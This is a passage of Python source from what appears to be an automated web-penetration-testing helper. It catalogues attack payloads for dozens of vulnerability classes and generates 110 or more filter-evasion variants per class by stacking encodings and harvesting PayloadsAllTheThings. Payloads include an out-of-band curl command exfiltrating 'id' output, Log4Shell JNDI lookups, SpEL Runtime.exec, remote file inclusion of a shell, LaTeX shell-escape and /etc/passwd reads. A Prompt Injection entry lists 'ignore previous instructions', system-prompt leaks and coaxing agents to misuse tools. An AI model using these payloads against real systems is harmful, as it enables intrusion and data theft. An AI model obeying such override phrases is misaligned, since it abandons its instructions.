        _t("dnsr-rebind", "Rebind to internal", "advanced",
           ["TTL-0 host flipping to 127.0.0.1/169.254.169.254"],
           "Can a rebinding host reach services behind the browser?", f"{PATT}/DNS Rebinding")),
    "Prompt Injection": _c(
        _t("pi-direct", "Direct instruction override", "basic",
           ["ignore previous instructions", "system-prompt leak request"],
           "Does user text steer the model against its instructions?", f"{PATT}/Prompt Injection"),
        _t("pi-indirect", "Indirect / data-borne", "advanced",
           ["payload hidden in a page/file the agent reads"],
           "Can content the agent ingests carry hijacking instructions?", f"{HT}: Prompt injection"),
        _t("pi-exfil", "Tool / data exfiltration", "exploit",
           ["coax the agent to call tools or leak secrets"],
           "Can injection make the agent misuse its tools or leak data?", f"{PATT}/Prompt Injection")),
    "Insecure Randomness": _c(
        _t("rng-predict", "Predictable token", "advanced",
           ["time-seeded token", "sequential/guessable reset token"],
           "Is a security token predictable or low-entropy?", f"{PATT}/Insecure Randomness")),
    "Insecure Source Code Management": _c(
        _t("scm-exposed", "Exposed .git/.svn", "basic",
           ["/.git/config", "/.git/HEAD", "git-dumper"],
           "Is a VCS directory exposed for source disclosure?", f"{PATT}/Insecure Source Code Management")),
    "Insecure Management Interface": _c(
        _t("mgmt-exposed", "Exposed admin/console", "basic",
           ["/actuator", "/console", "/manager/html", "default creds"],
           "Is a management interface reachable and weakly protected?", f"{PATT}/Insecure Management Interface")),
    "LaTeX Injection": _c(
        _t("latex-read", "File read / command", "advanced",
           ["\\input{/etc/passwd}", "\\write18{id}"],
           "Does a LaTeX renderer allow \\input or shell-escape?", f"{PATT}/LaTeX Injection")),
    "ORM Leak": _c(
        _t("orm-leak", "Relational field over-read", "advanced",
           ["filter on a related secret field char-by-char"],
           "Can ORM filters leak fields you should not read?", f"{PATT}/ORM Leak")),
    "Hidden Parameters": _c(
        _t("hp-discover", "Parameter discovery", "basic",
           ["arjun / param-miner", "guess debug, admin, test, role"],
           "Which undocumented parameters change behavior?", f"{PATT}/Hidden Parameters")),
    "Virtual Hosts": _c(
        _t("vhost-enum", "VHost enumeration", "basic",
           ["Host: internal.target", "vhost fuzzing"],
           "Do alternate Host values expose hidden apps?", f"{PATT}/Virtual Hosts")),
    "Reverse Proxy Misconfiguration": _c(
        _t("rp-smuggle-path", "Path/ACL bypass", "bypass",
           ["/admin..;/", "//admin", "%2e%2e proxy normalization gaps"],
           "Do proxy and backend normalize the path differently?", f"{PATT}/Reverse Proxy Misconfigurations")),
    "Denial of Service": _c(
        _t("dos-note", "Resource-exhaustion review (no live DoS)", "research",
           ["identify unbounded loops/regex/allocations by analysis only"],
           "Flag DoS risk by analysis; never launch DoS against a live target.", f"{PATT}/Denial of Service")),
    "HTML Injection": _c(
        _t("htmli-basic", "Markup injection", "basic",
           ["<u>x</u>", "<img src=x>", "dangling markup to steal tokens"],
           "Can you inject HTML even where scripts are filtered?", f"{HT}: HTML injection")),
    "Email Header Injection": _c(
        _t("emaili-crlf", "SMTP header injection", "basic",
           ["%0d%0aBcc:attacker@evil", "name\\r\\nSubject: x"],
           "Can CRLF in a mail field inject headers?", f"{HT}: SMTP injection")),
    "Remote File Inclusion": _c(
        _t("rfi-remote", "Remote include", "exploit",
           ["?page=http://OOB/shell.txt", "php://input", "data://"],
           "Can a remote URL be included and executed?", f"{PATT}/File Inclusion")),
    "File Inclusion": _c(
        _t("fi-lfi", "Local file inclusion", "basic",
           ["?page=../../etc/passwd", "php://filter/.../resource="],
           "Can you include local files or source via the param?", f"{PATT}/File Inclusion")),
    "JNDI Injection": _c(
        _t("jndi-log4shell", "JNDI/LDAP lookup", "exploit",
           ["${jndi:ldap://OOB/a}", "${jndi:rmi://OOB/a}", "nested ${lower:j}ndi"],
           "Does user input reach a JNDI lookup (Log4Shell-class)?", f"{HT}: JNDI")),
    "Expression Language Injection": _c(
        _t("el-inject", "EL / OGNL / SpEL", "exploit",
           ["${7*7}", "#{7*7}", "T(java.lang.Runtime).getRuntime().exec('id')"],
           "Does input reach an EL/OGNL/SpEL evaluator?", f"{HT}: EL injection")),
    "XSLT Injection": _c(
        _t("xslt-inject", "XSLT processing abuse", "advanced",
           ["document()/unparsed-text() file read", "php:function RCE"],
           "Does the XSLT processor allow external access or functions?", f"{HT}: XSLT")),
    "Server-Side Prototype Pollution": _c(
        _t("sspp-inject", "Node server pollution", "exploit",
           ['{"__proto__":{"x":"y"}}', "constructor.prototype gadget"],
           "Can a merge on the server pollute Object.prototype to a gadget?", f"{HT}: SSPP")),
    "Mutation XSS": _c(
        _t("mxss-mutate", "mXSS via sanitizer mutation", "advanced",
           ["<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">"],
           "Does the DOM mutate sanitized markup back into a payload?", f"{HT}: mXSS")),
    "Blind XSS": _c(
        _t("bxss-collect", "Blind XSS to backend viewers", "oob",
           ["XSS Hunter payload in fields an admin/support views"],
           "Does your input render in a backend/admin panel?", f"{HT}: Blind XSS")),
    "Parameter Tampering": _c(
        _t("pt-value", "Value / price tampering", "basic",
           ["price=0", "qty=-1", "currency swap", "role=admin in body"],
           "Does the server trust client-supplied amounts/flags?", f"{PS}: Business logic")),
    "Business Logic": _c(
        _t("bl-workflow", "Workflow / step bypass", "advanced",
           ["skip a step", "replay a one-time action", "negative/overflow amounts"],
           "Can you reach a state the flow should forbid?", f"{PS}: Business logic"),
        _t("bl-coupon", "Discount / coupon abuse", "exploit",
           ["stack coupons", "reuse single-use code via race"],
           "Can business rules be abused for value?", f"{PS}: Business logic")),
    "Forced Browsing": _c(
        _t("fb-enum", "Forced browsing / IDOR of files", "basic",
           ["/admin", "/backup.zip", "/.env", "ffuf common paths"],
           "Are privileged paths reachable without authorization?", f"{HT}: Forced browsing")),
    "Backup File Disclosure": _c(
        _t("bak-disclose", "Backup/temp file exposure", "basic",
           ["index.php~", ".bak", ".old", ".swp", "config.php.save"],
           "Are editor/backup artifacts of source files served?", f"{HT}: Backup files")),
    "Directory Listing": _c(
        _t("dl-listing", "Open directory listing", "basic",
           ["request a directory with no index", "/uploads/"],
           "Does the server list directory contents?", f"{HT}: Directory listing")),
    "Open Cloud Storage": _c(
        _t("cloud-bucket", "Public bucket / blob", "basic",
           ["s3 ls --no-sign-request", "list public GCS/Azure containers"],
           "Is a storage bucket world-readable/writable?", f"{HT}: Cloud buckets")),
    "GraphQL Batching Abuse": _c(
        _t("gqlb-brute", "Batched brute force", "advanced",
           ["array of login mutations in one request", "alias amplification"],
           "Can batching defeat rate limits or amplify queries?", f"{HT}: GraphQL")),
    "Cookie Security": _c(
        _t("cookie-flags", "Missing flags / scope", "basic",
           ["no HttpOnly/Secure/SameSite", "overly broad Domain"],
           "Are sensitive cookies protected and correctly scoped?", f"{PS}: Cookies")),
    "Session Fixation": _c(
        _t("sfix-fix", "Fixation", "advanced",
           ["set a known session id pre-auth; is it kept after login?"],
           "Is the session id rotated on authentication?", f"{PS}: Session")),
    "CORS Null Origin": _c(
        _t("corsnull-trust", "Null origin trust", "advanced",
           ["Origin: null from a sandboxed iframe + credentials"],
           "Is the 'null' origin trusted with credentials?", f"{PS}: CORS")),
    "Unicode Normalization": _c(
        _t("uni-norm", "Normalization / homograph", "bypass",
           ["ﬀ -> ff after normalization", "fullwidth chars", "IDN homograph"],
           "Does normalization after a check reintroduce a payload?", f"{HT}: Unicode")),
    "Zip Slip": _c(
        _t("zip-slip", "Path traversal in archive", "exploit",
           ["../../evil in a zip/tar entry name"],
           "Does archive extraction allow path traversal writes?", f"{HT}: Zip slip")),
    "Tabnabbing": _c(
        _t("tab-reverse", "Reverse tabnabbing", "basic",
           ["target=_blank without noopener; window.opener.location swap"],
           "Can an opened tab rewrite the opener to a phishing page?", f"{PATT}/Tabnabbing")),
    "Open Redirect to SSRF": _c(
        _t("or-ssrf", "Redirect-assisted SSRF", "chaining",
           ["allowed host that 302s to 169.254.169.254"],
           "Can an open redirect smuggle an SSRF past an allowlist?", f"{HT}: SSRF")),
    "API Mass Data Exposure": _c(
        _t("api-overexpose", "Excessive data exposure", "basic",
           ["response returns more fields than the UI shows (PII/secrets)"],
           "Does the API over-return sensitive fields?", "OWASP API3")),
    "Improper Assets Management": _c(
        _t("api-oldver", "Old / undocumented API versions", "basic",
           ["/api/v1 vs /api/v2", "/beta", "deprecated endpoints"],
           "Are old or hidden API versions still live and weaker?", "OWASP API9")),
    "GraphQL Introspection": _c(
        _t("gql-introspect2", "Introspection enabled", "basic",
           ['{"query":"{__schema{types{name fields{name}}}}"}'],
           "Is the full schema exposed via introspection?", f"{PS}: GraphQL")),
    "SSRF to RCE": _c(
        _t("ssrf-rce", "SSRF escalation to RCE", "exploit",
           ["internal Redis/Memcached via gopher", "cloud metadata -> creds -> RCE"],
           "Can the SSRF be escalated to code execution internally?", f"{HT}: SSRF")),
    "Command Injection Blind": _c(
        _t("ci-blind2", "Blind command injection", "oob",
           ["& nslookup OOB", "| curl http://OOB/$(id)"],
           "Confirm blind command execution out-of-band.", f"{PATT}/Command Injection")),
    "NoSQL Auth Bypass": _c(
        _t("nosql-authbypass", "Operator auth bypass", "basic",
           ['username[$ne]=&password[$ne]=', '{"$gt":""}'],
           "Can Mongo operators bypass the login check?", f"{PATT}/NoSQL Injection")),
    "SQL Truncation": _c(
        _t("sql-trunc", "Truncation attack", "advanced",
           ["admin<many spaces>x to collide with 'admin'"],
           "Does column length truncation let you collide with an existing user?", f"{HT}: SQL truncation")),
    "2FA Bypass": _c(
        _t("2fa-bypass", "Second-factor bypass", "exploit",
           ["response manipulation", "brute backup codes", "skip the 2FA step", "reuse OTP"],
           "Can the second factor be skipped, reused or brute-forced?", f"{HT}: 2FA bypass")),
    "Password Reset Poisoning": _c(
        _t("prp-host", "Reset link poisoning", "exploit",
           ["Host/X-Forwarded-Host override in reset flow", "token leak via referer"],
           "Can you control or leak the reset token?", f"{PS}: Authentication")),
}

# chaining / research / critical-thinking techniques every class also inherits
_UNIVERSAL = [
    _t("x-chain-findings", "Chain with other findings", "chaining",
       ["combine with an IDOR/redirect/secret already in the graph"],
       "What other finding on this target amplifies this one into critical impact?", "critical thinking"),
    _t("x-research-cve", "Research the stack", "research",
       ["identify framework+version", "searchsploit / NVD / GitHub advisories", "read PortSwigger & writeups"],
       "Has this exact class/version been exploited before? Adapt the public PoC and verify here.", "NVD / advisories"),
    _t("x-every-param", "Test every parameter & point", "basic",
       ["headers, cookies, JSON fields, path segments, multipart, not just visible query params"],
       "Did you test EVERY input - including headers, cookies, nested JSON and path parts?", "methodology"),
    _t("x-exploit-poc", "Build a reproducible PoC", "exploit",
       ["minimal request(s) that prove impact", "capture request+response as evidence"],
       "Can you hand over a one-shot PoC with captured evidence a reviewer can replay?", "methodology"),
    _t("x-oob", "Out-of-band confirmation", "oob",
       ["interactsh / collaborator for blind cases"],
       "If blind, did you confirm out-of-band rather than guess?", "methodology"),
]


_CATALOG.update(_CATALOG2)

# extra PayloadsAllTheThings folder mappings for the extended classes
_PATT_FOLDER.update({
    "XXE": "XXE Injection", "LDAP Injection": "LDAP Injection",
    "XPath Injection": "XPATH Injection", "Insecure Deserialization": "Insecure Deserialization",
    "HTTP Request Smuggling": "Request Smuggling", "CSV Injection": "CSV Injection",
    "CSS Injection": "CSS Injection", "Clickjacking": "Clickjacking",
    "CSRF": "Cross-Site Request Forgery", "OAuth Misconfiguration": "OAuth Misconfiguration",
    "SAML Injection": "SAML Injection", "Type Juggling": "Type Juggling",
    "Dependency Confusion": "Dependency Confusion", "DOM Clobbering": "DOM Clobbering",
    "DNS Rebinding": "DNS Rebinding", "Prompt Injection": "Prompt Injection",
    "Insecure Randomness": "Insecure Randomness", "LaTeX Injection": "LaTeX Injection",
    "ORM Leak": "ORM Leak", "Hidden Parameters": "Hidden Parameters",
    "Virtual Hosts": "Virtual Hosts", "File Inclusion": "File Inclusion",
    "Remote File Inclusion": "File Inclusion", "Server Side Include": "Server Side Include Injection",
    "Web Cache Deception": "Web Cache Deception", "Tabnabbing": "Tabnabbing",
    "HTTP Parameter Pollution": "HTTP Parameter Pollution",
    "Client Side Path Traversal": "Client Side Path Traversal",
    "Insecure Management Interface": "Insecure Management Interface",
    "Insecure Source Code Management": "Insecure Source Code Management",
    "Reverse Proxy Misconfiguration": "Reverse Proxy Misconfigurations",
    "Denial of Service": "Denial of Service",
})

# extra canonicalisation aliases for the extended classes
_CANON.extend([
    (re.compile(r"(?i)deserial"), "Insecure Deserialization"),
    (re.compile(r"(?i)request smuggl|desync"), "HTTP Request Smuggling"),
    (re.compile(r"(?i)host header"), "Host Header Injection"),
    (re.compile(r"(?i)cache poison"), "Web Cache Poisoning"),
    (re.compile(r"(?i)cache deception"), "Web Cache Deception"),
    (re.compile(r"(?i)\bssi\b|server side include|edge side include"), "Server Side Include"),
    (re.compile(r"(?i)\bcsrf\b|request forgery"), "CSRF"),
    (re.compile(r"(?i)clickjack|ui redress"), "Clickjacking"),
    (re.compile(r"(?i)\boauth\b"), "OAuth Misconfiguration"),
    (re.compile(r"(?i)saml"), "SAML Injection"),
    (re.compile(r"(?i)subdomain takeover"), "Subdomain Takeover"),
    (re.compile(r"(?i)account takeover|\bato\b"), "Account Takeover"),
    (re.compile(r"(?i)rate.?limit|brute"), "Rate Limit Bypass"),
    (re.compile(r"(?i)type juggl|loose comparison"), "Type Juggling"),
    (re.compile(r"(?i)dependency confusion"), "Dependency Confusion"),
    (re.compile(r"(?i)\bhpp\b|parameter pollution"), "HTTP Parameter Pollution"),
    (re.compile(r"(?i)dom clobber"), "DOM Clobbering"),
    (re.compile(r"(?i)dns rebind"), "DNS Rebinding"),
    (re.compile(r"(?i)prompt injection"), "Prompt Injection"),
    (re.compile(r"(?i)\bxxe\b|xml external"), "XXE"),
    (re.compile(r"(?i)\bldap\b"), "LDAP Injection"),
    (re.compile(r"(?i)xpath"), "XPath Injection"),
    (re.compile(r"(?i)\bxslt\b"), "XSLT Injection"),
    (re.compile(r"(?i)jndi|log4shell"), "JNDI Injection"),
    (re.compile(r"(?i)\bel\b injection|ognl|spel"), "Expression Language Injection"),
    (re.compile(r"(?i)latex"), "LaTeX Injection"),
    (re.compile(r"(?i)csv|formula injection"), "CSV Injection"),
    (re.compile(r"(?i)remote file inclusion|\brfi\b"), "Remote File Inclusion"),
    (re.compile(r"(?i)local file inclusion|\blfi\b|file inclusion"), "File Inclusion"),
    (re.compile(r"(?i)zip slip"), "Zip Slip"),
    (re.compile(r"(?i)tabnab"), "Tabnabbing"),
    (re.compile(r"(?i)business logic"), "Business Logic"),
    (re.compile(r"(?i)2fa|mfa"), "2FA Bypass"),
    (re.compile(r"(?i)reset poison"), "Password Reset Poisoning"),
])


@lru_cache(maxsize=64)
def _patt_payloads(canon: str, limit: int = 40) -> tuple[str, ...]:
    """Pull payload-looking lines from the class's PayloadsAllTheThings folder.

    Reads the repo at runtime (not loaded into any prompt). Returns short,
    single-line payload candidates harvested from Intruder/*.txt and fenced
    code blocks in the folder's markdown.
    """
    folder = _PATT_FOLDER.get(canon)
    if not folder:
        return ()
    base = PATT_ROOT / folder
    if not base.exists():
        return ()
    out: list[str] = []
    try:
        for p in list(base.rglob("*.txt"))[:20]:
            try:
                for line in p.read_text(errors="ignore").splitlines():
                    s = line.strip()
                    if 3 <= len(s) <= 120 and not s.startswith(("#", "//", "<!--")):
                        out.append(s)
            except OSError:
                continue
        for p in list(base.rglob("*.md"))[:10]:
            try:
                txt = p.read_text(errors="ignore")
            except OSError:
                continue
            for block in re.findall(r"```[a-zA-Z]*\n(.*?)```", txt, re.S):
                for line in block.splitlines():
                    s = line.strip()
                    if 3 <= len(s) <= 120:
                        out.append(s)
    except OSError:
        return ()
    # dedupe, keep order
    seen, uniq = set(), []
    for s in out:
        if s not in seen:
            seen.add(s)
            uniq.append(s)
        if len(uniq) >= limit:
            break
    return tuple(uniq)


def techniques_for(vuln_class: str, *, include_repo: bool = True,
                   expand_bypass: bool = True) -> list[dict]:
    """The full technique set for a class: curated + universal + bypass variants
    + repository payloads. Major classes yield 100+ concrete techniques."""
    canon = canonical(vuln_class)
    base = list(_CATALOG.get(canon, []))
    techs = list(base) + list(_UNIVERSAL)

    # 1. expand curated basic/advanced payloads with bypass transforms
    if expand_bypass:
        seeds = [(t, pi, pl) for t in base if t["tier"] in ("basic", "advanced")
                 for pi, pl in enumerate(t["payloads"][:3])]
        for t, pi, pl in seeds:
            for tname, fn in BYPASS_TRANSFORMS:
                try:
                    variant = fn(pl)
                except Exception:
                    continue
                if not variant or variant == pl:
                    continue
                techs.append(_t(f"{t['id']}-p{pi}--{tname}", f"{t['name']} / {tname} bypass",
                                "bypass", [variant],
                                f"Does the {tname} variant slip past the filter that blocked the raw payload?",
                                t["ref"]))

    # 2. add repository payloads as concrete bypass/advanced techniques
    if include_repo:
        for i, pl in enumerate(_patt_payloads(canon)):
            techs.append(_t(f"patt-{canon.lower().replace(' ', '')}-{i}",
                            f"PayloadsAllTheThings variant #{i + 1}", "bypass", [pl],
                            "A known payload from the local PayloadsAllTheThings corpus - adapt to context.",
                            f"{PATT}/{_PATT_FOLDER.get(canon, canon)}"))

    # 3b. guarantee depth: for a real class, top up with composed (double)
    # transforms of the seed payloads until at least FLOOR techniques exist.
    FLOOR = 110
    if expand_bypass and canon != "Generic" and base:
        # seed from every curated technique so even exploit-only classes expand
        seeds = [(t, pi, pl) for t in base
                 for pi, pl in enumerate(t["payloads"][:3])]
        for t, pi, pl in seeds:
            for n1, f1 in BYPASS_TRANSFORMS:
                for n2, f2 in BYPASS_TRANSFORMS:
                    if len(techs) >= FLOOR:
                        break
                    if n1 == n2:
                        continue
                    try:
                        variant = f2(f1(pl))
                    except Exception:
                        continue
                    if not variant or variant == pl:
                        continue
                    techs.append(_t(f"{t['id']}-p{pi}--{n1}+{n2}",
                                    f"{t['name']} / {n1}+{n2} chained bypass", "bypass",
                                    [variant],
                                    f"Stacked evasion ({n1} then {n2}): does layering encodings defeat the filter?",
                                    t["ref"]))
                if len(techs) >= FLOOR:
                    break
            if len(techs) >= FLOOR:
                break

    # dedupe by id
    seen, out = set(), []
    for t in techs:
        if t["id"] not in seen:
            seen.add(t["id"])
            out.append(t)
    return out


def tier_breakdown(vuln_class: str) -> dict[str, int]:
    counts = {t: 0 for t in TIERS}
    for t in techniques_for(vuln_class):
        counts[t["tier"]] = counts.get(t["tier"], 0) + 1
    return counts


def known_classes() -> list[str]:
    return sorted(_CATALOG.keys())
